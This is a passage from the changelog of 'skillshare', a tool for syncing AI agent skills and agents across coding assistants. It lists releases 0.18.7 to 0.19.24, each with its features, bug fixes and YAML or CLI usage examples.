#### Extras extension transforms

- **`extension` field on extras targets** — convert Markdown into a tool's native format during sync, for tools that don't read Markdown. Reference extensions ship for Gemini CLI (TOML commands) and Codex CLI (TOML agents):
  ```yaml
  extras:
    - name: commands
      targets:
        - path: .gemini/commands
          extension: gemini-commands    # transforms .md → .toml during sync
  ```
  Transforms run source → target only (`extras collect` skips them), use `copy` semantics, and never overwrite a local file or directory without `--force`. The Codex agents extension maps `name`, `description`, and `model` from frontmatter.
- **Manage extensions from the dashboard** — the Config page lists installed extensions with descriptions and guards against removing one that is still in use; the Extras page and Add Extra modal include a per-target extension picker.

#### List filtering

- **Filter skills by enabled/disabled status** — press `s` in the `list` TUI to cycle All → Enabled → Disabled, or use the `s:enabled` / `s:disabled` tag to combine status with other filters. The dashboard Resources page gains the same status filter.

### Bug Fixes

- **Hardened git remote handling** — remote URLs beginning with `-` (which git could misinterpret as a flag) are now rejected when setting or adding a remote, including via `skillshare init --remote`.
- **Dashboard pull keeps skill paths correct with scoped git roots** — pulling from a `root`, `agents`, or `extras` git scope no longer causes the follow-up sync to flatten paths such as `skills/foo` into the wrong skill name.
- **Transformed extras no longer show false drift** — dashboard diff/status checks now compare transformed filenames (for example `.md` → `.toml`) consistently, and missing extension definitions surface as warnings instead of silently falling back.
- **Safer reference transforms** — bundled TOML transforms now escape control characters correctly and stop hung transform commands instead of blocking sync indefinitely.

## [0.19.24] - 2026-05-27

### New Features

#### Local skill checkpoints

- **`skillshare commit`** — create a local git commit for source skills without pushing to the remote. This is useful when iterating locally and wanting a restore point before you are ready to share changes across machines. It stages all source changes and commits them with the provided message, and it works even when no git remote is configured.
  ```bash
  skillshare commit -m "Update writing skill"
  skillshare commit --dry-run
  ```
- **Dashboard local commit action** — the Git Sync page now has a **Commit locally** button alongside **Push** and **Pull**. It uses the same commit message and dry-run preview area, but only creates the local commit and never pushes.

### Bug Fixes

- **Dashboard update results stay current after updating** — after updating skills from the dashboard, successfully updated or already-current items are now marked **Up to date** and keep their latest check status instead of falling back to **Unchecked**.

## [0.19.23] - 2026-05-26

### Bug Fixes

- **Nested GitHub-installed skills stop reappearing as updateable after update** — `skillshare update` and the dashboard Update page now refresh the stored metadata for skills installed under a subdirectory, so items such as `tools/agent-browser` no longer keep showing **Update available** immediately after a successful update
- **Dashboard Update checks are remembered between visits** — the Update page now keeps the last completed check status in browser storage and shows the previous check time, so returning to the page no longer resets every item to **Unchecked**

## [0.19.22] - 2026-05-26

### Bug Fixes

- **Web UI install now handles mixed-track repos** — installing a repository that contains both skills and agents with **Track** enabled (for example `github/awesome-copilot`) used to fail with a `tracked install is ambiguous; pass --kind skill or --kind agent` error toast and no way forward. The dashboard now opens a kind picker showing skill and agent counts; choose **Skills** or **Agents** and the install proceeds with the chosen `--kind`. Refs: #167

### Performance

- **One fewer clone when recovering from a mixed-track install** — the install API now reports skill/agent counts in the ambiguity error itself, so the dashboard no longer re-clones the repository via `/api/discover` before showing the kind picker

## [0.19.21] - 2026-05-24

### Bug Fixes

- **Update page checks now finish for nested GitHub-installed skills** — the dashboard now matches check results by relative path as well as display name, so items such as `tools/agent-browser` no longer stay stuck on `Checking` after **Check All** completes
- **Update Selected now targets nested GitHub-installed skills correctly** — selecting an item installed under a subdirectory now sends its relative path (for example `tools/agent-browser`) to the update endpoint instead of the flattened display name
- **Remote update checks no longer wait indefinitely on Git prompts** — lightweight `git ls-remote` probes now disable interactive credential prompts and time out after 15 seconds, surfacing an error in the UI/CLI instead of leaving the update check spinner running forever

## [0.19.20] - 2026-05-24

### New Features

#### Web UI process management

- **`skillshare ui start` / `skillshare ui stop`** — run the web dashboard as a managed background process instead of holding a foreground shell. Re-running `start` reuses the existing healthy process; `stop` shuts it down using the remembered host/port. The legacy foreground `skillshare ui` and the `--no-open &` shell-backgrounding workaround keep working unchanged.
  ```bash
  skillshare ui start                 # start in background, return to shell
  skillshare ui start --clear-cache   # clear cached UI assets, then start
  skillshare ui stop                  # stop the background server
  ```
- **`--app` flag** — `skillshare ui start --app` opens the dashboard in a Chromium app-mode window (Chrome, Edge, Brave) so it gets its own Dock/taskbar entry and chrome-less frame on macOS, Windows, and Linux.

#### In-place upgrade from the dashboard

- **Update without leaving the browser** — the Update dialog and the Doctor page's Version card now show an **Update now** button. The dashboard runs `skillshare upgrade` on the host, restarts the local UI server, then auto-reloads the page once the new server reports healthy. Two new endpoints back this flow:
  ```
  POST /api/upgrade   # run skillshare upgrade in place
  POST /api/restart   # restart the UI server (optional { "clearCache": true })
  ```
  If the dashboard cannot reconnect on its own, it surfaces a message asking you to run `skillshare ui start` to bring the background server back up.
- **Doctor Version card redesign** — the version section now leads with a state-coloured icon (blue when an update is available, green when up to date), shows the version delta as `current → latest`, and hides the **Update now** button when there is nothing to upgrade.

#### Installable as a Progressive Web App

- **PWA support** — the dashboard now ships a `site.webmanifest`, app icons (192px / 512px), and a minimal service worker. Browsers that support it (Chrome, Edge, Safari, Brave) let you install Skillshare as a standalone desktop app from the address bar; offline cache covers the static shell so the dashboard opens even before the local server is reachable.

## [0.19.19] - 2026-05-23

### Bug Fixes

- **Tracked root-level `SKILL.md` repos now get integrity hashes** — `skillshare install <repo> --track` for single-skill repos with `SKILL.md` at the repo root now writes `file_hashes` into `.metadata.json`, so `skillshare doctor` can verify them instead of warning that integrity checks are unavailable. Running `skillshare update _repo` also backfills hashes for already-installed tracked root-skill repos that were created by v0.19.18. Refs: #165

## [0.19.18] - 2026-05-22

### Bug Fixes

- **Tracked repos with a root-level `SKILL.md` are fully supported** — installing a single-skill repo with `--track` (where `SKILL.md` sits at the repo root, not nested) used to report `Found 0 skill(s)`, skip metadata persistence, and omit the repo from `skillshare status` and `skillshare list`. Now the install reports the correct count, writes the tracked entry to `.metadata.json`, and the repo appears in status output with `skill_count: 1`. Cross-machine recovery via metadata works again for this layout. The misleading `Run skillshare sync to distribute skills` next-step hint is also suppressed when the install produced zero skills or agents. Refs: #163
- **GitLab SSH URLs with nested subgroups now produce a clean tracked-repo name** — `skillshare install git@gitlab.example.com:org/subgroup/my-skills.git --track` previously stored the repo under a directory name containing the subgroup path; the resolved name is now just `my-skills`, matching the existing HTTPS subgroup behavior

## [0.19.17] - 2026-05-22

### New Features

- **`doctor` warns on overlapping skill paths** — `skillshare doctor` now flags two classes of duplicate-skill problems before they reach the runtime picker. Refs: #135
  ```
  ! Shared path ~/.agents/skills ← universal, warp
  ! codex will see content from: universal
      ~/.agents/skills ← universal
  ```
  The first warning fires when two enabled targets resolve to the same primary path. The second fires when an enabled target's runtime also scans a directory another enabled target writes to (e.g. Codex Desktop reads `~/.agents/skills` in addition to `~/.codex/skills`). Both checks are pure metadata — no filesystem probing, no runtime calls. `skillshare sync` also prints a one-line hint when overlap is detected, pointing back to `doctor` for the full breakdown:
  ```
  ! Skill path overlap across 2 target(s) — run `skillshare doctor` for details
  ```

### Bug Fixes

- **`cline` target path reverted to `~/.cline/skills`** — the cline target was briefly pointing at the shared `~/.agents/skills` root, which doesn't match the official cline documentation. Restored to the brand-specific `~/.cline/skills` (global) and `.cline/skills` (project). If you synced cline between v0.19.14 and v0.19.16, re-run `skillshare sync` to move skills to the correct location

## [0.19.16] - 2026-05-21

### New Features

- **Global config `sources:` map** — global mode now accepts the same `sources:` map shipped for project mode in v0.19.15. Override skills, agents, or extras source directories from a single place:
  ```yaml
  # ~/.config/skillshare/config.yaml
  sources:
    skills: ~/work/skills
    agents: ~/work/agents
    extras: ~/work/extras
  ```
  Each key is optional. Existing top-level `source:` / `agents_source:` / `extras_source:` fields continue to work unchanged; when both formats are set, `sources.<key>` wins. Fresh `skillshare init -g` writes the new `sources:` shape; existing configs are never auto-rewritten

### Behavior Changes

- **`extras init` no longer silently backfills `extras_source:`** — running `skillshare extras init <name>` on a global config without an explicit extras source used to write the derived `extras_source:` path back into your `config.yaml`. The runtime now resolves the extras parent on the fly, so the legacy field stays empty unless you set it yourself. Same change applies to the equivalent server endpoint (`POST /api/extras`)
- **`extras source <path>` writes to whichever field the user already configured** — if `sources.extras` is already set, the command updates that key; otherwise it falls back to the legacy `extras_source` field. This prevents the new value from being silently shadowed by `sources.extras`

## [0.19.15] - 2026-05-20

### New Features

- **Custom project source directories** — project mode can now read skills, agents, and extras from any directory in your repo. Useful for co-locating skill content with existing project documentation. Refs: #153, #162
  ```yaml
  # .skillshare/config.yaml
  sources:
    skills: ./docs/skills
    agents: ./docs/agents
    extras: ./docs/extras
  targets:
    - claude
  ```
  Each key is optional — omit to fall back to `.skillshare/<type>/`. Paths are resolved from the project root; absolute paths and `~` work too. `skillshare init -p` still seeds the default `.skillshare/` directories. Trash, backups, and operation logs always stay under `.skillshare/` regardless of `sources` settings

### Behavior Changes

- **Project commands fail closed on malformed `config.yaml`** — `uninstall`, `new`, `enable`/`disable`, and `check` now return `failed to load project config` instead of silently falling back to `.skillshare/skills`. With custom `sources`, the old fallback could have operated on the wrong directory. Fix any YAML errors (e.g. `targets: {}` → `targets: []`) and the command will succeed
- **Sync rejects source/target path overlap** — `skillshare sync -p` errors when `sources.skills` or `sources.agents` aliases or nests with a target path. Without this check, `sync --force` could delete the configured source directory. Common safe layout: `sources.skills: ./docs/skills` with a `claude` target (no overlap)

## [0.19.14] - 2026-05-20

### Refactoring

- **Unified Gemini and Antigravity targets** — the standalone `gemini` target has been merged into `antigravity`. The shared skill path `~/.gemini/skills` is now served by the `antigravity` target. Old names `gemini`, `gemini-cli`, and `antigravity-cli` continue to work as aliases

### Bug Fixes

- **Audit: Swift files are now scannable** — `.swift` files are included in security audit scans alongside `.go`, `.py`, `.ts`, and other source files
- **Audit: reduced false positives** — tightened publisher-claim extraction to avoid flagging ordinary phrases like "from CSV data" as organization claims. Bracket placeholders like `[Count] ([Percentage]%)` no longer trigger dangling-link warnings. Common documentation domains (MDN, Apple Developer, etc.) are excluded from external-link findings
- **Audit: uppercase URI schemes no longer flag as dangling links** — custom URI schemes like `VSCode://` are now correctly recognized as external links

## [0.19.13] - 2026-05-17

### Bug Fixes

- **Tracked skills now retain custom name and branch from config** — previously, `skillshare update` on a tracked repo re-derived the directory name from the clone URL (e.g. `_owner-repo`), ignoring any custom `name:` set in `config.yaml`. Now the resolution priority is: `--name` flag > config `name:` > URL-derived name. Similarly, a non-default `branch:` in config is now respected during clone and update. Refs: #158

## [0.19.12] - 2026-05-14

### Bug Fixes

- **Project `skills:` in config.yaml no longer stripped** — previously, project-mode commands silently removed the `skills:` section from `.skillshare/config.yaml` during an internal migration, leaving no committable record of remote skill dependencies. Now `skills:` stays in `config.yaml` as the declarative source of truth. Teammates can clone the repo and run `skillshare install -p` to install all listed skills. Refs: #157
  ```yaml
  # .skillshare/config.yaml — committed to git
  targets:
    - claude
    - cursor
  skills:
    - name: pdf
      source: anthropic/skills/pdf
    - name: review
      source: github.com/team/skills/code-review
      group: frontend
  ```
  `skillshare install <source> -p` automatically adds the skill to `config.yaml`. `skillshare uninstall` removes it. Runtime metadata (hashes, timestamps) stays in `.metadata.json` (gitignored)

## [0.19.11] - 2026-05-14

### New Features

- **`preserve_tilde_on_save`** — opt-in config flag that folds `$HOME` prefixes back to `~` when saving `config.yaml`. Keeps the on-disk config portable across machines when shared via dotfiles (stow, chezmoi, yadm, bare git repo). Refs: #155
  ```yaml
  preserve_tilde_on_save: true
  ```
  Non-home absolute paths (e.g. `/opt/shared/skills`) are passed through unchanged. The in-memory config is unaffected — `Load()` still expands `~` as usual

### Bug Fixes

- Fixed `skillshare init -p` not gitignoring `.skillshare/backups/` — backup artifacts from project-mode agent sync could be accidentally committed

## [0.19.10] - 2026-05-12

### Bug Fixes

- Fixed `skillshare update --all` creating duplicate `.metadata.json` entries with `../../...` relative-path keys when the skills source directory is a symlink or custom location. Existing metadata keys such as `browser/agent-browser` now stay stable during update. Refs: #152

## [0.19.9] - 2026-05-11

### New Features

- **Context cost summary after sync** — `skillshare sync` now displays a one-line token cost summary showing always-loaded and on-demand context usage per target. Targets with identical token counts are grouped on a single line. Refs: #150
  ```
  ✔ Synced 47 skill(s) to 4 target(s) in 312ms
    Context: ~12.4K always-loaded · ~58.2K on-demand (claude, cursor, codex, opencode)
  ```
- **Configurable budget warnings** — set token budget thresholds in `config.yaml`. When `sync` or `analyze` detects a target exceeding the budget, a warning shows the top 3 offenders by token count
  ```yaml
  context_budget:
    warn_always_loaded_tokens: 10000   # default; 0 = disabled
    warn_on_demand_tokens: 100000      # default; 0 = disabled
  ```
  Defaults to 10K always-loaded / 100K on-demand. Set to `0` to disable
- **`--quiet` / `-q` flag for sync** — suppresses the token summary and budget warnings. JSON output (`--json`) always includes `context_cost` regardless of `--quiet`
- **Context cost in Web UI** — the Sync page now displays token cost groups and budget violation warnings after each sync

### Bug Fixes

- Fixed `skillshare install` failing with `http://` protocol URLs (contributed by @eekryuos)

## [0.19.8] - 2026-05-08

### New Features

- **Shell completion** — new `skillshare completion` command generates tab-completion scripts for bash, zsh, fish, PowerShell, and Nushell. Supports `--install` to auto-write the script to the correct platform path. Refs: #148
  ```bash
  skillshare completion bash --install    # one-line setup
  skillshare completion zsh --install
  skillshare completion fish --install
  skillshare completion powershell --install
  skillshare completion nushell --install
  ```
  Covers all commands, subcommands, and per-command flags. Bash, zsh, and PowerShell scripts auto-detect aliases (e.g. `alias ss=skillshare`) and register completions for them

## [0.19.7] - 2026-05-05

### New Features

- **Azure DevOps Server (on-premises) support** — added `azure_hosts` config parameter for self-hosted Azure DevOps Server instances on custom domains. Previously, only `dev.azure.com` and `*.visualstudio.com` were recognized; custom-domain URLs would fail with an incorrect `.git` suffix in the clone URL. Refs: #147
  ```yaml
  azure_hosts:
    - azuredevops.mycompany.com
  ```
  ```bash
  skillshare install https://azuredevops.mycompany.com/Org/Project/_git/Repo
  ```
  Works in both global and project configs. For CI/CD, use the `SKILLSHARE_AZURE_HOSTS` environment variable (comma-separated, merged with config file values)

## [0.19.6] - 2026-05-05

### New Features

- **8 new agent targets** — added AiderDesk, CodeArts Agent (Huawei), Code Studio (Syncfusion), Devin for Terminal (Cognition), Dexto, ForgeCode, Rovo Dev (Atlassian), and Tabnine CLI. Total built-in targets: 64+
- **Cursor project path updated to `.agents/skills`** — Cursor officially supports `.agents/skills` as a project-level skill path alongside `.cursor/skills`. The project path now uses the ecosystem-standard `.agents/skills` convention, matching Cursor's official documentation. The global path (`~/.cursor/skills`) and agents paths are unchanged
- **Automatic target inference from directory structure** — skills organized under a target's project path are now automatically scoped to that target during sync, without needing `targets:` in SKILL.md frontmatter. For example, placing a skill at `.cursor/skills/my-skill/` in the source directory automatically restricts it to the `cursor` target
  ```
  source/
    .cursor/skills/browse/     → syncs only to cursor
    .factory/skills/bench/     → syncs only to droid
    openclaw/skills/investigate/ → syncs only to openclaw
    shared/my-tool/            → syncs to all targets (no inference)
  ```
  Inference matches against the project paths defined in `targets.yaml`. When multiple targets share the same path (e.g. `universal`, `codex`, `amp` all use `.agents/skills`), the skill is correctly scoped to all of them

### Bug Fixes

- Fixed host path inference only returning the canonical target name when multiple targets share the same project path — `.agents/skills/` skills now correctly infer all sharing targets instead of just `universal`
- Fixed `skillshare update` failing for skills originally installed at the repo root of an orchestrator (multi-skill) repository — the update now correctly detects the repo layout and re-applies subdirectory extraction

## [0.19.5] - 2026-04-23

### New Features

#### Search Experience

- **Skill preview modal** — clicking a search result card or table row now opens a preview modal that renders the remote `SKILL.md` so you can read the full content before installing. The **Install** button has moved inside the modal
  ```bash
  skillshare ui              # open Search, click any result
  ```
  Backed by a new `GET /api/preview?source=owner/repo/path` endpoint that fetches `SKILL.md` from the GitHub Contents API with a Git Tree fallback for hub sources, plus a 5-minute in-memory cache. If the fetch fails but hub metadata exists, the modal falls back to showing the description and tags instead of an error. Refs: #141

- **Higher-quality search results** — the scoring formula that ranked search hits was dominated by name matches (45%) while stars — the strongest quality signal — only contributed 5%, so zero-star personal experiments often outranked well-known skill repos. Weights are now rebalanced (name 30%, description 20%, stars 25%, source 25%), with a better star-count curve in the 5–50 range where most useful skills live
- **Low-quality result filtering** — search now filters out 0-star non-preferred repos, results with very short descriptions, and known spam orgs, and boosts preferred hubs like `anthropics/skills` and `vercel-labs/skills`. Results are also deduplicated when the same skill appears from multiple sources
- **Repo-scoped search queries** — you can now search inside a specific repo (or subdirectory) using `owner/repo` or `owner/repo/subdir` patterns
- **Frontmatter validation** — search results without valid `SKILL.md` frontmatter are filtered out, so non-skill `.md` files no longer appear in results

#### Skill Detail Editor

- **Editable source URL on skill detail page** — the skill editor now exposes a **Source URL** field so you can correct or reassign the upstream URL without touching disk
  ```bash
  skillshare ui              # open any skill's detail page → edit Source URL
  ```
  For tracked repos, updating one skill's source URL updates every sibling skill from the same repo and rewrites the git remote origin to match. Saving source-URL-only changes skips the diff review dialog
- Backed by a new `PATCH /api/resources/{name}/source` endpoint

### Bug Fixes

- Fixed a skill lookup collision when a standalone skill and a tracked-repo skill shared the same base name — detail-page requests now prefer an exact `FlatName` match before falling back to the base name, so the correct skill is always returned
- Fixed spurious frontmatter diffs when only the body or source URL changed — the YAML serializer now preserves the original formatting (quote style, line wrapping) unless a field's value actually changed
- Fixed `IntersectionObserver` on the Search page not reconnecting after "load more", so infinite scrolling now continues to fire as you reach the bottom of the list
- Fixed background page scrolling when a modal was open — `DialogShell` now locks body scroll for all modal dialogs

### Improvements

- **Keyboard-accessible search results** — search result cards and table rows now have `role="button"` with `tabIndex=0` and respond to Enter/Space, so the preview modal can be opened without a mouse
- **Bounded preview cache** — the preview cache is now capped at 200 entries with TTL purge plus a full reset on overflow to prevent unbounded memory growth on long-running UI sessions
- **Shared input components in the frontmatter editor** — the editor now uses the same `Input` / `Textarea` primitives as the rest of the UI (with a new `size="sm"` variant) for visual consistency, and the editor header now uses the shared `KindBadge` / `SourceBadge` components

## [0.19.4] - 2026-04-22

### Bug Fixes

- **UI install no longer deletes local source files** — installing a skill from a local path via the Web UI would permanently delete the original source directory after discovery. The cleanup logic now only removes temporary directories created by git clones, leaving user directories untouched. CLI installs were unaffected. Refs: #139

### Improvements

- **`$ARGUMENTS` tokens highlighted on detail page** — skill detail pages in the Web UI now render `$ARGUMENTS` placeholders with the same warning-badge style used in the editor, making them easier to spot when reviewing a skill's content

## [0.19.3] - 2026-04-18

### New Features

#### Web-Based Skill Editor

- **Edit skills directly in the Web UI** — the resource detail page now has an **Edit** action that opens a full in-browser editor, replacing the previous read-only view. Changes are saved back to the source `SKILL.md` through a new `POST /api/resources/:name/content` endpoint
  ```bash
  skillshare ui              # then open any skill and click Edit
  ```

- **Two-pane Markdown editor** — side-by-side textarea and live preview with synced scrolling. A mode toggle in the status bar switches between Edit / Split / Preview (`⌘P` cycles), and `⌘S` saves while `Esc` cancels. An outline drawer lets you jump to any heading, and the status bar shows token / word / line / file counts with a 5K-character budget warning

- **Structured frontmatter editor** — all 13 official SKILL.md fields are grouped into Identity / Invocation / Execution / Metadata sections with field-appropriate controls: switch toggles for booleans, segmented control for enums, and chip inputs for list-valued fields. A shared 1,536-character budget is enforced across `description` + `when_to_use`. A raw **YAML mode** is also available, and round-trips cleanly with the Fields view. Legacy root-level `targets:` is automatically migrated to `metadata.targets` on load

- **Diff review before save** — saving opens a side-by-side diff modal so you can confirm every change before writing to disk. The YAML serializer emits plain scalars when safe, so the diff no longer shows spurious quote wrapping for values containing `:`, `*`, `#`, or `"`

- **Open in local editor** — a new `POST /api/resources/:name/open` endpoint opens the skill file in your preferred local editor (via `$EDITOR`), useful when you prefer `vim` / VS Code over the browser editor

- **Targets visible in detail sidebar** — the resource detail sidebar now shows a **Targets** row when `metadata.targets` is set, so you can see at a glance which targets a skill is scoped to

#### Web UI Localization

- **11 languages in the Web UI** — every page is now fully translated. Pick your language from the language switcher in the top navigation bar; the preference is saved to your browser and auto-detected on first visit from `navigator.languages`
  - Supported: English, 中文, 日本語, 한국어, Español, Français, Deutsch, فارسی, Português (BR), Bahasa Indonesia
  - Persian (فارسی) automatically switches the layout to right-to-left

## [0.19.2] - 2026-04-14

### New Features

- **Local agent count in Targets** — the Targets page and `skillshare target --json` now show how many local (non-source) agents exist per target alongside the linked/expected counts. The Collect button appears for targets with local agents and routes directly to the Collect page with the correct scope pre-selected
  ```bash
  skillshare target --json   # agentLocalCount field in each target
  ```

- **Richer `target list --json` output** — each target entry now includes `targetNaming` (effective naming strategy, e.g. `flat`), `sync` (skill sync summary), and `agentSync` (agent sync summary), making JSON output more useful for scripted workflows and external tooling
  ```bash
  skillshare target list --json   # targetNaming, sync, agentSync per target
  ```

### Bug Fixes

- Fixed batch uninstall for agents — selecting multiple agents from the same tracked repo on the Uninstall page sent only the repo name instead of individual agent names, causing all uninstalls to fail with "agent not found". The confirmation dialog now correctly lists each agent and the API receives individual names
- Fixed empty state messages on the Resources and Uninstall pages — switching to the Agents tab with no agents installed now shows "No agents installed" instead of the generic "No skills installed" text
- Fixed Health Check theme display — the Theme check on the Web UI always showed a warning with technical internals (`fallback-dark-no-tty`, `no_color: false`) that users couldn't understand. Now the CLI and UI both show human-readable messages like "auto-detected from terminal" or "set via SKILLSHARE_THEME", and the UI no longer shows a false warning caused by the server subprocess lacking a terminal

## [0.19.1] - 2026-04-13

### Bug Fixes

- **Orchestrator repos no longer copy the entire repository** — installing a multi-skill repo with a root `SKILL.md` (e.g. `skillshare install user/project`) previously copied the entire repo root into the root skill directory, including source code, assets, CI configs, and build scripts. Now the root skill installs only its `SKILL.md`, and each child skill installs as an independent flat directory. Refs: #124
  ```
  # Before: skills/MyProject/ contained the entire repo
  # After:
  skills/MyProject/SKILL.md       ← root skill (SKILL.md only)
  skills/child-a/...              ← independent child
  skills/child-b/...              ← independent child
  ```

- **Structured output no longer corrupted by update notices** — `--json`, `-j`, and `--format json/sarif/markdown` modes could emit a trailing human-readable update notification into stdout, producing invalid JSON for downstream consumers. The update check is now skipped entirely in structured-output modes, and the notification itself writes to stderr as a safety net. Refs: #129

## [0.19.0] - 2026-04-11

### New Features

#### Agent Management

Agents are now a first-class resource type alongside skills. You can install, sync, audit, and manage agent files (`.md`) across agent-capable targets (Claude, Cursor, OpenCode, Augment) with the same workflow as skills.

- **Agents source directory** — agents live in `~/.config/skillshare/agents/` (or `.skillshare/agents/` in project mode). `skillshare init` creates the directory automatically, and `agents_source` is a new config field that can be customized
  ```bash
  skillshare init              # creates skills/ and agents/
  skillshare init -p           # same for project mode
  ```

- **Positional kind filter** — most commands accept an `agents` keyword to scope the operation to agents only. Without it, commands operate on skills (existing behavior is unchanged)
  ```bash
  skillshare sync agents             # sync agents only
  skillshare sync --all              # sync skills + agents + extras
  skillshare list agents             # list installed agents
  skillshare check agents            # detect drift on agent repos
  skillshare update agents --all     # update every agent
  skillshare audit agents            # scan agents for security issues
  skillshare uninstall agents foo    # uninstall a single agent
  skillshare enable foo --kind agent
  skillshare disable foo --kind agent
  ```

- **Install agents from repos** — `install` auto-detects agents in three layouts:
  - `agents/` convention subdirectory
  - mixed-kind repos with both `SKILL.md` and `agents/`
  - pure-agent repos (root `.md` files, no `SKILL.md`)
  ```bash
  skillshare install github.com/team/agents            # auto-detect
  skillshare install github.com/team/repo --kind agent # force agent mode
  skillshare install github.com/team/repo --agent cr   # specific agents
  ```
  Conventional files (`README.md`, `LICENSE.md`, `CHANGELOG.md`) are automatically excluded

- **Tracked agent repos** — agents can be installed with `--track` for git-pull updates, including nested discovery. `check`, `update`, `doctor`, and `uninstall` all recognise tracked agent repos, and the `--group` / `-G` flag filters by repo group

- **Agent sync modes** — merge (default, per-file symlink), symlink (whole directory), and copy are all supported. `skillshare sync agents` skips targets that don't declare an `agents:` path and prints a warning

- **`.agentignore` support** — agents can be excluded via `.agentignore` and `.agentignore.local` using the same gitignore-style patterns as `.skillignore`. The Web UI Config page now has a dedicated `.agentignore` tab

- **Agent audit** — `skillshare audit` scans agent files individually against the full audit rule set, with Skills/Agents tab switching in both the TUI and Web UI. Audit results carry a `kind` field so tooling can filter by resource type

- **Agent backup and restore** — sync automatically backs up agents before applying changes, in both global and project mode. The backup TUI and trash TUI tag agents with an `[A]` badge and route restores to the correct source directory

- **Project-mode agent support** — every agent command works in project mode with `-p`. Agents are reconciled alongside skills into `.skillshare/`

- **JSON output for agents** — `install --json` and `update --json` now emit agent-aware payloads and apply the same audit block-threshold gate as skills. Useful for scripted agent workflows
  ```bash
  skillshare update agents --json --audit-threshold high
  ```

- **Kind badges** — TUI and Web UI surface `[S]` / `[A]` badges throughout (list, diff, audit, trash, backup, detail, update, targets pages) so you can tell at a glance what kind of resource you're looking at

#### Unified Web UI Resources

- **`/resources` route** — the old `/skills` page is now `/resources`, with Skills and Agents tabs. Tab state persists to localStorage, and the underline tab style follows the active theme (playful mode gets wobble borders)

- **Targets page redesign** — equal Skills and Agents sections, with a modal picker for adding targets. Filter Studio links include a `?kind=` param so you jump directly to the right context

- **Update page redesign** — a new three-phase flow (selecting → updating → done) with skills/agents tabs, group-based sorting, and status cards. EventSource streaming is properly cleaned up on page change

- **Filter Studio agent support** — agent filters can be edited via `PATCH /api/targets/:name` (`agent_include`, `agent_exclude`, `agent_mode`) and via the CLI through new flags on `skillshare target <name>`:
  ```bash
  skillshare target claude --add-agent-include "team-*"
  skillshare target claude --remove-agent-include "team-*"
  skillshare target claude --agent-mode copy       # merge | symlink | copy
  ```
  The UI Filter Studio is a single-context view driven by `?kind=skill|agent`

- **Audit cache** — audit results are now cached with React Query and invalidated on mutation. The audit card icon colour follows the max severity, and the count no longer mixes agent totals with finding counts

- **Collect page scope switcher** — a new segmented control lets you collect skills or agents from targets

#### Theme System

- **`internal/theme` package** — unified light/dark terminal palette with WCAG-AA-compliant light colours and softened dark primary. Resolution order: `NO_COLOR` > `SKILLSHARE_THEME` > OSC 11 terminal probe > dark fallback. All TUIs, list output, audit output, and plain CLI output now route through the theme
  ```bash
  SKILLSHARE_THEME=light skillshare list
  SKILLSHARE_THEME=dark skillshare audit
  ```
  `skillshare doctor` includes a theme check to help debug unreadable colours

#### Install & TUI Polish

- **Explicit `SKILL.md` URLs resolve to one skill** — pasting a direct `blob/.../SKILL.md` URL now installs only that skill, bypassing the orchestrator pack prompt. Previously, the URL would trigger the full multi-select picker even though the intent was clear
  ```bash
  skillshare install https://github.com/team/repo/blob/main/frontend/tdd/SKILL.md
  ```
  Refs: #124

- **Radio checklist follows the cursor** — the single-select TUI (used for orchestrator selection, branch selection, and similar flows) now auto-selects the focused row. No more confusing empty-selection state — pressing Enter always confirms the item your cursor is on

- **Diff TUI** — single-line items with group headers instead of the old verbose-per-item layout. Agent diffs are shown with an `[A]` badge

- **List TUI** — entries are now grouped by tracked repo root and local top directory, with a new `k:kind` filter tag for quick agent/skill filtering inside the fuzzy filter

#### Centralized Metadata Store

- **`.metadata.json` replaces sidecar files and `registry.yaml`** — installation metadata is now stored in a single atomic file per source (`~/.config/skillshare/skills/.metadata.json`). This fixes long-standing issues with grouped skill collisions (e.g. two skills both named `dev` in different folders) where the old basename-keyed registry would mix them up
  - **Automatic migration** — the first load after upgrade reads any existing `registry.yaml` and per-skill `.skillshare-meta.json` sidecars, merges them into `.metadata.json`, and cleans up the old files. Idempotent — safe to run repeatedly
  - **Full-path keys** — lookups use the full source-relative path, so nested skills never collide
  - No user action required; existing installs continue to work

### Bug Fixes

- **Sync extras no longer flood when `agents` target overlaps** — targets that declare an extras entry called `agents` are now skipped automatically when agent sync is active, preventing duplicate file writes
- **Nested agent discovery** — `check agents` now uses the recursive discovery engine, so agents in sub-folders (e.g. `demo/code-reviewer.md`) are detected correctly
- **Doctor drift count excludes disabled agents** — agents disabled via `.agentignore` no longer count toward the drift total reported by `skillshare doctor`
- **Audit card mixes counts** — the Web UI audit card no longer mixes agent counts with finding counts, and excludes `_cross-skill` from the card total (shown separately)
- **Audit scans disabled agents too** — the audit scan walks every agent file regardless of `.agentignore` state, so hidden agents still get checked
- **List TUI tab bar clipping** — the tab bar no longer gets cut off in the split-detail layout on narrow terminals
- **Sync extras indent** — removed the stray space between the checkmark and the path in `sync` extras output; summary headers are now consistent across skills, agents, and extras
- **UI skill detail agent mode** — the detail page hides the Files section for agents (single-file resources), remembers the selected tab via localStorage, and shows the correct folder-view labels
- **Sync page layout** — the stats row and ignored-skills grouping are now easier to scan
- **Button warning variant** — the shared `Button` component now supports a `warning` variant that was already referenced by several pages
- **Check progress bar pop-in** — removed the loading progress bar that caused layout shift on the Skills page
- **Tracked repo check status** — the propagated check status is now applied to every item within the repo, not just the root
- **Target name colouring in doctor** — only the status word is coloured in `doctor` target output, not the full line

### Breaking Changes

- **`audit --all` flag removed** — use the positional kind filter instead:
  ```bash
  skillshare audit                # skills (default, unchanged)
  skillshare audit agents         # agents only
  ```
  The old `--all` flag is gone because audit now runs per kind and the Web UI has dedicated tabs

## [0.18.9] - 2026-04-07

### New Features

- **Relative symlinks in project mode** — `skillshare sync -p` now creates relative symlinks (e.g., `../../.skillshare/skills/my-skill`) instead of absolute paths. This makes the project directory portable — rename it, move it, or clone it on another machine and all skill symlinks continue to work. Global mode continues to use absolute paths. Existing absolute symlinks are automatically upgraded to relative on the next sync

### Bug Fixes

- **Status version detection** — `skillshare status` no longer reports `! Skill: not found or missing version` when the version is stored under `metadata.version` in the SKILL.md frontmatter. Previously, the `status` command used its own local parser that only checked for a top-level `version:` key, while `doctor` (fixed in v0.18.7) and `upgrade` already used the correct shared parser

## [0.18.8] - 2026-04-06

### Bug Fixes

- **Sync no longer deletes registry entries for installed skills** — running `skillshare sync` (or project-mode `sync -p`) would silently remove `registry.yaml` entries for skills whose source files were not present on disk. This meant that installing a skill and then syncing could erase the installation record entirely. Sync now leaves the registry untouched — only `install` and `uninstall` manage registry entries

## [0.18.7] - 2026-04-04

### New Features

#### Folder-Level Target Display & Bulk Editing

